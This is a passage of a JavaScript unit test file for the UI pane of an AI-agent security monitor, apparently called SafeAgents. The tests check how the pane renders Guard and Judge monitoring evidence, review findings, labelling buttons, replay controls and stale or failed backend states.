    assert.doesNotMatch(JSON.stringify(h.draw()), /PRIVATE ACTION FAILURE/, change);
    if (change === 'sessions') h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'current' } });
    if (change === 'verification') h.nodes(h.draw()).find(n => n.type === 'input').props.onChange({ target: { checked: false } });
    if (change === 'owner') h.values.focusedSessionOwner = { connectionId: 'local', profile: 'default' };
    if (change === 'close') h.open();
    assert.doesNotMatch(JSON.stringify(h.draw()), /PRIVATE ACTION FAILURE/, `${change} round-trip`);
  }
});

test('late action failures cannot repopulate errors after a filter or owner round-trip', async () => {
  for (const name of ['Expected', 'Inspect raw capture', 'Replay pending captures']) {
    for (const change of ['sessions', 'verification', 'owner', 'close']) {
      const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
      let reject;
      h.ctx.rest = () => new Promise((_, fail) => { reject = fail; });
      const request = h.nodes(h.draw()).find(n => isButton(n, name)).props.onClick();
      const filter = value => change === 'sessions'
        ? h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value } })
        : h.nodes(h.draw()).find(n => n.type === 'input').props.onChange({ target: { checked: value } });
      if (change === 'sessions') { filter('all'); h.draw(); filter('current'); }
      if (change === 'verification') { filter(true); h.draw(); filter(false); }
      if (change === 'owner') { h.values.focusedSessionOwner = { connectionId: 'B', profile: 'default' }; h.draw(); h.values.focusedSessionOwner = { connectionId: 'local', profile: 'default' }; }
      if (change === 'close') { h.close(); h.open(); }
      h.draw(); reject(new Error('LATE PRIVATE FAILURE')); await request;
      const alerts = h.nodes(h.draw()).filter(n => n.props.role === 'alert').map(visibleText).join(' ');
      assert.doesNotMatch(alerts, /LATE PRIVATE FAILURE/, `${name}: ${change}`);
      assert.equal(replaySelector(h).props.disabled, false, 'pending state is released after completion');
    }
  }
});

test('unavailable or stale resources erase action failures and raw without recovery reviving late responses', async () => {
  for (const failure of ['activity', 'status', 'stale']) {
    const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
    const click = text => h.nodes(h.draw()).find(n => isButton(n, text)).props.onClick();
    await click('Inspect raw capture');
    h.ctx.rest = async () => { throw new Error('OLD FAILURE'); };
    await click('Expected'); await click('Replay pending captures');
    let reject;
    h.ctx.rest = () => new Promise((_, fail) => { reject = fail; });
    const request = click('Expected');
    if (failure === 'activity') h.errors.events = new Error('offline');
    if (failure === 'status') h.errors.status = new Error('offline');
    if (failure === 'stale') h.data.status.observed_at = 0;
    h.draw(); // flush cleanup effects, as React does after the failed read
    const privateState = () => h.nodes(h.draw()).filter(n => n.props.role === 'alert' || n.type === 'pre').map(visibleText).join(' ');
    assert.doesNotMatch(privateState(), /OLD FAILURE|LOCAL RAW SECRET/, failure);
    delete h.errors.events; delete h.errors.status; h.data.status.observed_at = new Date().toISOString(); h.draw();
    reject(new Error('LATE FAILURE')); await request;
    assert.doesNotMatch(privateState(), /OLD FAILURE|LATE FAILURE|LOCAL RAW SECRET/, `${failure} recovery`);
  }
});

test('pending actions retain busy gating for retained callbacks and Replay stays busy across filters', async () => {
  for (const name of ['Expected', 'Inspect raw capture', 'Replay pending captures']) {
    const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
    const buttons = h.nodes(h.draw()).filter(n => isAnyButton(n) && ['Expected', 'Inspect raw capture', 'Replay pending captures'].includes(childText(n)));
    const select = replaySelector(h).props.onChange;
    let finish;
    h.ctx.rest = (path, options) => { h.calls.push({ path, options }); return new Promise(done => { finish = done; }); };
    const pending = buttons.find(n => childText(n) === name).props.onClick();
    if (name === 'Replay pending captures') {
      h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'all' } });
    }
    const tree = h.draw();
    if (name === 'Expected') {
      // Labels save in the background (the card shows the label at once): a second click on the same
      // finding never posts twice; other actions stay available.
      await buttons.find(n => childText(n) === 'Expected').props.onClick();
      assert.equal(h.calls.filter(c => c.path === '/label').length, 1, 'no duplicate label post');
      finish({ success: true }); await pending;
      continue;
    }
    assert.ok(h.nodes(tree).filter(n => isAnyButton(n) && ['Inspect raw capture', 'Replay pending captures'].includes(childText(n))).every(n => n.props.disabled), name);
    // Directly invoke retained callbacks; disabled presentation alone is not a guard.
    for (const button of buttons.filter(n => childText(n) !== 'Expected')) {
      const duplicate = button.props.onClick();
      assert.equal(h.calls.length, 1, `${name}: ${childText(button)}`);
      await duplicate;
    }
    select({ target: { value: 'qev' } });
    assert.equal(replaySelector(h).props.value, 'lite');
    finish({ success: true, content: 'fixture' }); await pending;
    assert.equal(replaySelector(h).props.disabled, false);
  }
});

test('changing the next Replay model clears only its start error, not an event review failure', async () => {
  const h = harness(); h.c.plugin.register(h.ctx); chooseReplay(h, 'lite');
  h.ctx.rest = async () => { throw new Error('fixture rejection'); };
  await h.nodes(h.draw()).find(n => childText(n) === 'Expected').props.onClick();
  await replayButton(h).props.onClick();
  const tree = chooseReplay(h, 'qev');
  const replay = h.nodes(tree).find(n => n.props['aria-label'] === 'Replay controls');
  assert.doesNotMatch(visibleText(replay), /Replay start failed/);
  assert.match(JSON.stringify(h.nodes(tree).find(n => n.type === 'article')), /Review failed: fixture rejection/);
  assert.equal(replayButton(h, tree).props.disabled, false);
});

function monitoringFixture(overrides = {}) {
  return { state: 'verified', scope: 'current_managed_run', detail: 'Verified managed run',
    run: { id: 7, generation: 'run-generation', started_at: 1794355200, listen: '127.0.0.1:8789' },
    policy: { mode: 'log-only', scanner_enabled: true, judge_enabled: true, journal_enabled: true, block_severity: 'high', judge_failure: 'fail-open' },
    guard: { reviewed: 14, passed: 10, warn: 1, flagged: 2, blocked: 1 },
    judge: { consulted: 3, allow: 1, block: 1, errors: 1,
      last_consultation: { time: 1794355203, outcome: 'error' }, last_success: { time: 1794355202, outcome: 'block' }, last_failure: { time: 1794355203, outcome: 'error' } },
    ...overrides };
}

test('monitoring hierarchy renders run Guard and Judge evidence before activity with audit counts near visible Replay', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.monitoring = monitoringFixture();
  h.data.status.route_activity = { attempts: 21, last_attempt: 1794355201 };
  h.data.status.judge = { state: 'available', model: replayModels[0] };
  h.data.status.counts = { traffic_captures: 8, verification_captures: 2, replay_attempts: 4, reviewed_events: 3 };
  const tree = h.draw(), nodes = h.nodes(tree), text = visibleText(openAll(tree));
  const section = label => nodes.find(n => n.props['aria-label'] === label);
  assert.match(visibleText(section('Guard monitoring')), /Current managed run/);
  assert.match(visibleText(section('Guard monitoring')), /14 Reviewed\s+10 PASS\s+1 WARN\s+2 FLAG\s+1 BLOCK/);
  assert.match(visibleText(section('Guard monitoring')), /Log-only.*Scanner: Enabled.*Judge: Enabled.*Journal: Enabled/);
  assert.match(visibleText(section('Judge consultations')), /3 Consultations\s+1 Allow\s+1 Block\s+1 Errors/);
  for (const [label, outcome, stamp] of [['Last consultation', 'error', 1794355203], ['Last success', 'block', 1794355202], ['Last failure', 'error', 1794355203]]) {
    assert.ok(visibleText(section('Judge consultations')).includes(`${label}: ${h.c.displayTime(stamp)} · ${outcome}`));
  }
  assert.match(text, /21 provider attempts/);
  assert.match(text, /not SafeAgents receipts/);
  assert.doesNotMatch(visibleText(section('Guard monitoring')), /provider attempts/);
  assert.ok(nodes.indexOf(section('Guard monitoring')) < nodes.findIndex(n => n.type === 'h3' && n.props.children === 'Activity'));
  const audit = section('Evaluation & audit');
  assert.match(visibleText(audit), /Stored history/);
  assert.match(visibleText(audit), /8 Judge captures/);
  // Details summary order (mockup): layers, verdicts, Replay, audit tiles, the diagnostics fold, then findings and activity.
  assert.ok(nodes.indexOf(section('Replay controls')) < nodes.indexOf(audit));
  assert.ok(nodes.indexOf(audit) < nodes.findIndex(n => n.type === 'article'));
  assert.match(text, /Replay pending captures/);
});

test('monitoring distinguishes verified zero consultations from unverified, degraded, missing and failed evidence', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const sections = () => {
    const tree = h.draw(), nodes = h.nodes(tree);
    return { guard: visibleText(nodes.find(n => n.props['aria-label'] === 'Guard monitoring')), judge: visibleText(nodes.find(n => n.props['aria-label'] === 'Judge consultations')) };
  };
  const zeroJudge = { consulted: 0, allow: 0, block: 0, errors: 0, last_consultation: null, last_success: null, last_failure: null };
  h.data.status.monitoring = monitoringFixture({ judge: zeroJudge });
  assert.match(sections().judge, /0 Consultations\s+0 Allow\s+0 Block\s+0 Errors/);
  assert.match(sections().judge, /Last consultation: None in current managed run/);
  h.data.status.monitoring = monitoringFixture({ state: 'unverified', guard: { reviewed: 0, passed: 0, warn: 0, flagged: 0, blocked: 0 }, judge: zeroJudge });
  assert.match(sections().guard, /No verified managed SafeAgents run\./);
  assert.match(sections().guard, /Guard totals and policy unavailable\./);
  assert.doesNotMatch(sections().guard, /Reviewed|Policy unknown/);
  assert.match(sections().judge, /No verified managed SafeAgents run\./);
  assert.match(sections().judge, /Judge consultation totals unavailable\./);
  assert.doesNotMatch(sections().judge, /None in current managed run|0 Consultations|Unknown Consultations/);
  h.data.status.monitoring = monitoringFixture({ state: 'degraded', guard: { reviewed: 4, passed: null, warn: null, flagged: 2, blocked: null }, judge: { ...zeroJudge, consulted: null, allow: null, block: null, errors: 2 } });
  assert.match(sections().guard, /Degraded.*4 Reviewed\s+Unknown PASS/);
  assert.match(sections().judge, /Unknown Consultations\s+Unknown Allow\s+Unknown Block\s+2 Errors/);
  h.data.status.monitoring.policy = { mode: 'log-only', scanner_enabled: false, judge_enabled: false, journal_enabled: false, block_severity: 'critical', judge_failure: 'fail-closed' };
  assert.match(sections().guard, /Scanner: Disabled.*Judge: Disabled.*Journal: Disabled.*critical.*fail-closed/);
  for (const failure of ['missing', 'wrong-scope', 'stale', 'error']) {
    h.data.status.monitoring = failure === 'missing' ? undefined : monitoringFixture(failure === 'wrong-scope' ? { scope: 'stored_history' } : {});
    h.data.status.observed_at = failure === 'stale' ? 0 : new Date().toISOString();
    h.errors.status = failure === 'error' ? new Error('offline') : null;
    assert.match(sections().guard, /No verified managed SafeAgents run\./, failure);
    assert.doesNotMatch(sections().guard, /Reviewed/, failure);
    assert.match(sections().judge, /Judge consultation totals unavailable\./, failure);
    assert.doesNotMatch(sections().judge, /Last consultation:.*error/, failure);
  }
});

function attentionEvent(overrides = {}) {
  return { id: 'journal:canonical', source: 'safeagents', session_id: null, tool: 'terminal', time: 1794355205,
    verdict: 'flagged', signals: [{ id: 'side_channel.model_call', severity: 'high' }], judge_consultation: 'not_consulted', judge_outcome: null,
    identity_status: 'matched', review_conflict: false, review_id: 'journal:canonical', journal_id: 'journal:canonical', call_id: 'call-7',
    capture_id: null, review_aliases: [], human_label: null, reviewable: true, inspectable: false, scores: [], ...overrides };
}

test('Needs review leads native Activity with unassociated verdict, signals and consultation evidence without score placeholders', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.monitoring = monitoringFixture();
  h.data.status.attention = { healthy: true, scope: 'current_managed_run', needs_review: 1, events: [attentionEvent()] };
  const tree = h.draw(), nodes = h.nodes(tree);
  const attention = nodes.find(n => n.props['aria-label'] === 'Findings');
  assert.ok(attention);
  const text = visibleText(attention);
  assert.match(text, /1 need you · same open findings as the Overview/);
  assert.match(text, /Current managed run · open and labelled findings/);
  assert.doesNotMatch(text, /Unassociated with Hermes sessions/, 'findings now link to conversations');
  assert.doesNotMatch(text, /Captured call/);
  assert.match(text, /side_channel\.model_call/);
  assert.match(text, /FLAG · HIGH/);
  assert.match(text, /terminal · SafeAgents/);
  assert.match(text, /Judge not consulted · blocking finding/);
  assert.ok(text.includes(h.c.displayTime(1794355205)));
  assert.doesNotMatch(text, /No model scores|score provenance|Execution unknown/);
  assert.ok(nodes.indexOf(attention) < nodes.findIndex(n => n.type === 'h3' && n.props.children === 'Activity'));
  const row = h.nodes(attention).find(n => n.type === 'article');
  assert.match(visibleText(row), /Label it afterwards · labels change nothing that already ran/);
  assert.equal(h.nodes(row).some(n => childText(n) === 'Inspect raw capture'), false, 'journal-only finding has no raw capture');
  await h.nodes(row).find(n => childText(n) === 'Expected').props.onClick();
  assert.equal(h.calls.at(-1).path, '/label');
  assert.equal(h.calls.at(-1).options.body.id, 'journal:canonical');
  assert.equal(h.calls.at(-1).options.body.value, 'authorized');
});

test('journal-only finding explains the matched rule without claiming the action happened', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 3, events: [
    attentionEvent({ signals: [], rule_reason: 'proxy_state_reference' }),
    attentionEvent({ id: 'journal:unknown', signals: [], rule_reason: 'PRIVATE_FIXTURE' }),
    attentionEvent({ id: 'journal:network', signals: [], rule_reason: 'unsourced_host' }),
  ] };
  const attention = h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Findings');
  const text = visibleText(attention);
  assert.match(text, /References the SafeAgents state folder or journal/);
  assert.match(text, /References a network host not found in the conversation/);
  assert.doesNotMatch(text, /PRIVATE_FIXTURE/);
});

test('reviewed findings stay visible in follow-up outside the recent list', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1,
    events: [attentionEvent({ id: 'journal:ordinary' })],
    follow_up_count: 1, follow_up_events: [attentionEvent({ follow_up: true, human_label: 'insufficient-context' })] };
  h.data.stack = { state: 'off', launchable: true, components: stackComponents() };
  let nodes = h.nodes(h.draw());
  assert.equal(nodes.some(n => n.props['aria-label'] === 'Findings'), false);
  assert.equal(nodes.some(n => n.props['data-event-id'] === 'journal:ordinary'), false);
  const attention = nodes.find(n => n.props['aria-label'] === 'Follow-ups');
  assert.ok(attention);
  assert.match(visibleText(attention), /1 follow-up/);
  const close = h.nodes(attention).find(n => String(n.props?.['aria-label'] || '').startsWith('Close follow-up'));
  assert.ok(close && !close.props.disabled);
  await close.props.onClick();
  assert.equal(h.calls.at(-1).path, '/follow-up');
  assert.equal(h.calls.at(-1).options.body.id, 'journal:canonical');
  assert.equal(h.calls.at(-1).options.body.open, false);
  h.errors.status = new Error('offline'); h.draw();
  const writes = h.calls.filter(c => c.path === '/follow-up').length;
  await close.props.onClick();
  assert.equal(h.calls.filter(c => c.path === '/follow-up').length, writes);
});

test('attention trusts only backend canonical joins, removes proven duplicates and routes raw inspection by capture ID', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const joined = attentionEvent({ id: 'journal:joined', journal_id: 'journal:joined', review_id: 'journal:joined', capture_id: 'capture:joined', review_aliases: ['capture:joined'], inspectable: true, judge_consultation: 'consulted', judge_outcome: 'block', scores: [scoreFixture('live', 'qev', 0.95, { would_flag: true })] });
  const unrelated = attentionEvent({ id: 'journal:separate', journal_id: 'journal:separate', review_id: 'journal:separate', tool_call_id: 'unproven-common-call', call_id: joined.call_id, identity_status: 'partial' });
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 2, events: [joined, unrelated] };
  h.data.events.events = [
    { id: 'native', source: 'hermes', session_id: 's', tool: 'native-tool', reviewable: false },
    { id: 'capture:joined', source: 'safeagents', session_id: null, tool: 'duplicate-tool', reviewable: true, inspectable: true },
    { id: 'capture:unproven', source: 'safeagents', session_id: null, tool: 'unproven-tool', call_id: joined.call_id, reviewable: true, inspectable: true },
  ];
  h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'all' } });
  const tree = h.draw(), nodes = h.nodes(tree), attention = nodes.find(n => n.props['aria-label'] === 'Findings');
  assert.match(visibleText(attention), /Stored history/);
  assert.equal(h.nodes(attention).filter(n => n.type === 'article').length, 2, 'shared call fields do not prove a detector join');
  assert.equal(nodes.filter(n => n.type === 'article').length, 4, 'joined capture duplicate removed but unproven capture and native event retained');
  assert.doesNotMatch(visibleText(tree), /duplicate-tool/);
  assert.match(visibleText(tree), /unproven-tool/);
  assert.match(visibleText(attention), /Judge: QEV · Block · 0\.95/);
  assert.doesNotMatch(visibleText(attention), /Would flag/);
  const row = h.nodes(attention).find(n => n.props['data-event-id'] === 'journal:joined');
  await h.nodes(row).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  assert.equal(h.calls.at(-1).options.body.id, 'capture:joined');
  assert.equal(h.calls.at(-1).options.body.include_content, true);
  assert.match(JSON.stringify(h.draw()), /LOCAL RAW SECRET/);
  assert.equal(h.nodes(h.draw()).filter(n => n.type === 'pre').length, 1);
  assert.equal(h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.value, 'all');
});

test('attention keeps findings and needs-review totals separate and exposes identity and review conflicts without approvals', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, events: [
    attentionEvent({ id: 'conflict', review_conflict: true, identity_status: 'conflict', human_label: 'authorized' }),
    attentionEvent({ id: 'labeled', human_label: 'authorized', verdict: 'suspicious', identity_status: 'partial', judge_consultation: 'unknown' }),
  ] };
  const first = h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Findings');
  assert.match(visibleText(first), /1 need you.*2 recent · 1 labelled \(collapsed/);
  h.nodes(first).find(n => n.props?.['data-collapsed'] === true && n.type === 'article').props.children.props.onClick();  // open the labelled one
  const attention = h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Findings');
  const text = visibleText(attention);
  assert.match(text, /Review conflict/);
  assert.doesNotMatch(text, /Not correlated to a Hermes session/, 'the stale correlation line is gone; the detail panel links conversations');
  assert.match(text, /WARN.*Judge consultation unknown/);
  const conflictRow = h.nodes(attention).find(n => n.type === 'article');
  const conflictDetails = h.nodes(conflictRow).find(n => n.type === 'details');
  conflictDetails.props.open = true;
  assert.match(visibleText(conflictDetails), /Identity status: conflict/);
  const partialRow = h.nodes(h.nodes(attention).filter(n => n.type === 'article')[1]).find(n => n.type === 'details');
  partialRow.props.open = true;
  assert.match(visibleText(partialRow), /Identity status: partial/);
  const conflict = h.nodes(attention).find(n => n.props['data-event-id'] === 'conflict');
  const labeled = h.nodes(attention).find(n => n.props['data-event-id'] === 'labeled');
  assert.equal(h.nodes(conflict).some(n => n.props['aria-pressed'] === true), false, 'conflicting historical labels do not present one selected value');
  const selected = h.nodes(labeled).find(n => n.props['aria-pressed'] === true);
  assert.equal(childText(selected), 'Expected');
  assert.match(selected.props.style.border, /var\(--ui-accent\)/);
  assert.doesNotMatch(text, /Approved|Allow tool|Block tool|not executed|not stopped/);
});

test('attention capture capabilities reject retained inspection when the canonical capture identity changes', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'current_managed_run', needs_review: 1, events: [attentionEvent({ capture_id: 'capture:old', inspectable: true })] };
  const inspect = h.nodes(h.draw()).find(n => n.props['data-event-id'] === 'journal:canonical');
  const retained = h.nodes(inspect).find(n => childText(n) === 'Inspect raw capture').props.onClick;
  h.data.status.attention.events[0].capture_id = 'capture:new'; h.draw();
  await retained();
  assert.equal(h.calls.length, 0, 'retained callback must not dispatch obsolete capture ID');
  const current = h.nodes(h.draw()).find(n => n.props['data-event-id'] === 'journal:canonical');
  await h.nodes(current).find(n => childText(n) === 'Inspect raw capture').props.onClick();
  assert.equal(h.calls.at(-1).options.body.id, 'capture:new');
  h.data.status.attention.events[0].capture_id = null; h.draw();
  const missing = h.nodes(h.draw()).find(n => n.props['data-event-id'] === 'journal:canonical');
  const unavailable = h.nodes(missing).find(n => childText(n) === 'Inspect raw capture');
  assert.equal(unavailable?.props.disabled ?? true, true, 'an attention event needs a concrete capture ID even if capability is inconsistent');
  await retained();
  assert.equal(h.calls.length, 1);
});

test('recorder groups under Storage and technical failures stay out of review findings', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.components = [{ id: 'recorder', label: 'Capture recording', healthy: false,
    write_errors: 1, detail: 'Capture recording state; historical write errors do not imply inference failure.' }];
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, failed_judge_attempts: 2,
    events: [attentionEvent(), attentionEvent({ id: 'capture:error', verdict: null, signals: [] })] };
  const tree = h.draw(), nodes = h.nodes(tree);
  const storage = nodes.find(n => n.props['aria-label'] === 'Storage');
  const components = nodes.find(n => n.props['aria-label'] === 'Components');
  assert.ok(storage, 'Storage group exists');
  assert.ok(h.nodes(storage).some(n => n.props.children === 'Recorder'),
    'recorder appears under Storage with its short label (accessible label keeps the full name)');
  assert.ok(!h.nodes(components).some(n => n.props.children === 'Recorder'),
    'recorder is not grouped under Components');
  const attention = nodes.find(n => n.props['aria-label'] === 'Findings');
  assert.equal(h.nodes(attention).filter(n => n.type === 'article').length, 1,
    'a technical capture failure is not rendered as a review finding');
  assert.match(visibleText(attention), /1 need you · same open findings as the Overview/);
  const diagnostics = nodes.find(n => n.type === 'details' && n.nodes?.('summary') === undefined
    && h.nodes(n).some(child => child.type === 'summary' && child.props.children === 'Diagnostics'));
  openAll(diagnostics);
  assert.match(visibleText(diagnostics), /Failed judge attempts: 2 · recorded, excluded from review/);
  h.data.status.attention.failed_judge_attempts = null; h.draw();
  const reopened = h.nodes(h.draw()).find(n => n.type === 'details' && h.nodes(n).some(child => child.type === 'summary' && child.props.children === 'Diagnostics'));
  openAll(reopened);
  assert.match(visibleText(reopened), /Failed judge attempts: Unknown/);
});

test('error captures in all sessions render findings without review actions', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.events.events = [
    { id: 'capture:error', source: 'safeagents', session_id: null, tool: null, status: 'error',
      execution: 'not_intercepted', reviewable: false, inspectable: false, time: 1794355210,
      scores: [{ role: 'live', model: replayModels[0], score: null, threshold: .88, would_flag: null, error: true, provisional: true }] },
  ];
  h.nodes(h.draw()).find(n => n.props['aria-label'] === 'Activity scope').props.onChange({ target: { value: 'all' } });
  const tree = h.draw(), nodes = h.nodes(tree);
  const row = nodes.find(n => n.type === 'article'
    && h.nodes(n).some(child => child.props['data-technical-id'] === 'capture:error'));
  assert.ok(row, 'the technical failure remains visible as an event');
  assert.equal(h.nodes(row).some(n => childText(n) === 'Expected'), false,
    'no review buttons on a technical failure in All sessions');
  assert.match(visibleText(row), /Captured call/);
  h.calls.length = 0;
});

test('invalid attention envelopes fail closed locally without erasing independent Guard and Ready judge evidence', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.monitoring = monitoringFixture();
  h.data.status.judge = { state: 'available', model: replayModels[0], capture_enabled: false, capture_errors: 12 };
  h.data.status.attention = { healthy: true, scope: 'current_managed_run', needs_review: 1, events: [attentionEvent()] };
  const retained = h.nodes(h.draw()).find(n => n.props['data-event-id'] === 'journal:canonical');
  const review = h.nodes(retained).find(n => childText(n) === 'Expected').props.onClick;
  for (const invalid of [
    { healthy: true, scope: 'unsupported', needs_review: 0, events: [attentionEvent()] },
    { healthy: true, scope: 'stored_history', needs_review: 0, events: 'not-an-array' },
    { healthy: true, scope: 'stored_history', needs_review: 0, events: [null] },
    { healthy: true, scope: 'stored_history', needs_review: 0, events: [attentionEvent({ signals: [null] })] },
  ]) {
    h.data.status.attention = invalid;
    const tree = h.draw(), nodes = h.nodes(tree);
    const attention = nodes.find(n => n.props['aria-label'] === 'Findings');
    assert.match(visibleText(attention), /Unknown · open findings unavailable/);
    assert.equal(h.nodes(attention).some(n => n.type === 'article'), false);
    assert.match(visibleText(nodes.find(n => n.props['aria-label'] === 'Guard monitoring')), /14 Reviewed/);
    await review();
    assert.equal(h.calls.length, 0);
  }
});

const now = Date.parse('2026-11-10T16:00:00Z');
test('coverage separates observation from enforcement and distrusts stale or unknown health', () => {
  const c = load();
  assert.equal(typeof c.coverageView, 'function');
  const status = { observed_at: new Date(now).toISOString(), observation: { state: 'observing', provider: 'recorded provider' }, enforcement: { state: 'not_enabled' }, components: [{ healthy: true }] };
  assert.equal(c.coverageView(status, null, now).label, 'Observing');
  assert.equal(c.coverageView(status, null, now).enforcement, 'Not enabled');
  assert.equal(c.coverageView(status, null, now + 61000).healthy, false);
  assert.equal(c.coverageView({ ...status, observation: { state: 'unknown' } }, null, now).healthy, false);
  assert.equal(c.coverageView(status, new Error('offline'), now).label, 'Backend unavailable');
  assert.equal(c.coverageView(null, null, now).label, 'Checking coverage');
});


test('DEBUG update-arrival keeps details toggles and review buttons live', async () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  const first = attentionEvent({ id: 'journal:one', journal_id: 'journal:one', review_id: 'journal:one', reviewable: true });
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, events: [first] };
  h.draw();
  const late = attentionEvent({ id: 'journal:two', journal_id: 'journal:two', review_id: 'journal:two', reviewable: true });
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 2, events: [first, late] };
  const tree = h.draw(), attention = h.nodes(tree).find(n => n.props['aria-label'] === 'Findings');
  const articles = h.nodes(attention).filter(n => n.type === 'article');
  console.error('articles after update:', articles.length);
  const details = h.nodes(articles[0]).find(n => n.type === 'details');
  details.props.open = true;
  const expected = h.nodes(details).find(n => childText(n) === 'Expected');
  console.error('Expected button present:', !!expected);
  if (expected) {
    await expected.props.onClick();
    console.error('label call recorded:', h.calls.filter(c => (c.path || '').includes('label')).length);
  }
});

test('review buttons recover after a transient subsystem and status outage clears', async () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  const button = tree => h.nodes(tree).find(n => isButton(n, 'Expected'));
  let tree = h.draw();
  assert.equal(button(tree).props.disabled, false, 'baseline: review enabled');
  // outage: status errors AND review subsystem reports unhealthy (judge down with pane open)
  h.errors.status = new Error('offline');
  h.data.status.subsystems = { review: { healthy: false, detail: 'Review unavailable' } };
  h.data.status.observed_at = 0;
  tree = h.draw();
  assert.equal(button(tree).props.disabled, true, 'during outage: review disabled');
  // recovery: backend healthy again, fresh status
  delete h.errors.status;
  delete h.data.status.subsystems;
  h.data.status.observed_at = Date.now() / 1000;
  tree = h.draw();
  assert.equal(button(tree).props.disabled, false, 'after recovery: review must re-enable');
  await button(tree).props.onClick();
  assert.ok(h.calls.some(c => (c.path || '').includes('label')), 'label write must go through after recovery');
});

test('plain activity rows show their detail text at the first details level, not only nested', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.events.events = [
    { id: 'plain', session_id: 's', tool: 'write', source: 'hermes', execution: 'tool_returned', reviewable: false, detail: 'Native lifecycle caveat' },
  ];
  const row = h.nodes(h.draw()).find(n => n.type === 'article');
  const details = h.nodes(row).find(n => n.type === 'details'); details.props.open = true;
  const visible = visibleText(details);
  assert.match(visible, /Native lifecycle caveat/, 'detail text must appear at the first details level');
  assert.equal(h.nodes(details).some(n => n !== details && [n.props?.children].flat().find(child => child?.type === 'summary')?.props?.children === 'Technical details'), false, 'no nested toggle on a bare row');
  assert.match(visible, /Event ID/, 'identity flattens into the first level');
});

test('diagnostics discloses pane refresh and status data age', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.status.observed_at = Date.now() / 1000 - 30;
  const diag = h.nodes(h.draw()).find(n => n.type === 'details' && h.nodes(n).some(c => c.type === 'summary' && c.props.children === 'Diagnostics'));
  openAll(diag);
  const text = visibleText(diag);
  assert.match(text, /Pane refresh: \d+s ago/, 'pane liveness must be visible');
  assert.match(text, /status data \d+s old/, 'status data age must be visible');
});

test('technical identity trims the redundant session prefix from turn and api-request ids', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.events.events = [
    { id: 'native', session_id: 's', turn_id: 's:s:a11fbbec',
      api_request_id: 's:s:a11fbbec:api:2',
      tool: 'vision_analyze', source: 'hermes', execution: 'tool_returned', reviewable: false },
  ];
  const row = h.nodes(h.draw()).find(n => n.type === 'article');
  const details = h.nodes(row).find(n => n.type === 'details'); details.props.open = true;
  const text = visibleText(details);
  assert.match(text, /Turn: s:a11fbbec/, 'session prefix appears once');
  assert.match(text, /API request: s:a11fbbec:api:2/);
  assert.doesNotMatch(text, /s:s:/, 'no duplicated session prefix in display');
});



test('pane does not create a raw CSS scroll context', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  const pane = h.nodes(h.draw()).find(n => n.type === 'div' && n.props['data-pane-root'] === true);
  assert.ok(pane, 'pane wrapper exists');
  assert.equal(pane.props.style.overflowY, undefined, 'scrolling belongs to the SDK ScrollArea, not raw overflow');
});

test('pane scrolls through the SDK ScrollArea, not raw CSS overflow', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  const pane = h.nodes(h.draw()).find(n => n.type === 'div' && n.props.style?.display === 'flex' && n.props.style?.flexDirection === 'column');
  assert.ok(pane, 'pane root is a flex column filling the tile');
  const scroller = h.nodes(pane).find(n => n.type === 'ScrollArea');
  assert.ok(scroller, 'SDK ScrollArea owns scrolling');
  assert.equal(pane.props.style.overflowY, undefined, 'no raw overflow on the root');
  assert.ok(h.nodes(scroller).some(n => n.props['aria-label'] === 'Security'), 'panel renders inside the scroll area');
});

test('review label buttons form an equal-width centered row', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  const row = h.nodes(h.draw()).find(n => n.type === 'article');
  const buttons = ['Expected', 'Unwanted', "Can't tell"].map(label => h.nodes(row).find(n => isButton(n, label)));
  for (const [i, button] of buttons.entries()) {
    assert.ok(button, `button ${i} present`);
    assert.equal(button.props.style.flex, buttons[0].props.style.flex, `button ${i} takes an equal cell`);
    assert.equal(button.props.style.justifyContent, 'center', `button ${i} centers its label`);
    assert.match(button.props.style.border, /1px solid var\(--ui-/, `button ${i} has a visible outline so it reads as a button`);
  }
});

const stackComponents = (up = [false, false, false]) => [
  { id: 'model', label: 'Decision model', up: up[0] },
  { id: 'judge', label: 'Judge adapter', up: up[1] },
  { id: 'proxy', label: 'SafeAgents proxy', up: up[2] },
];
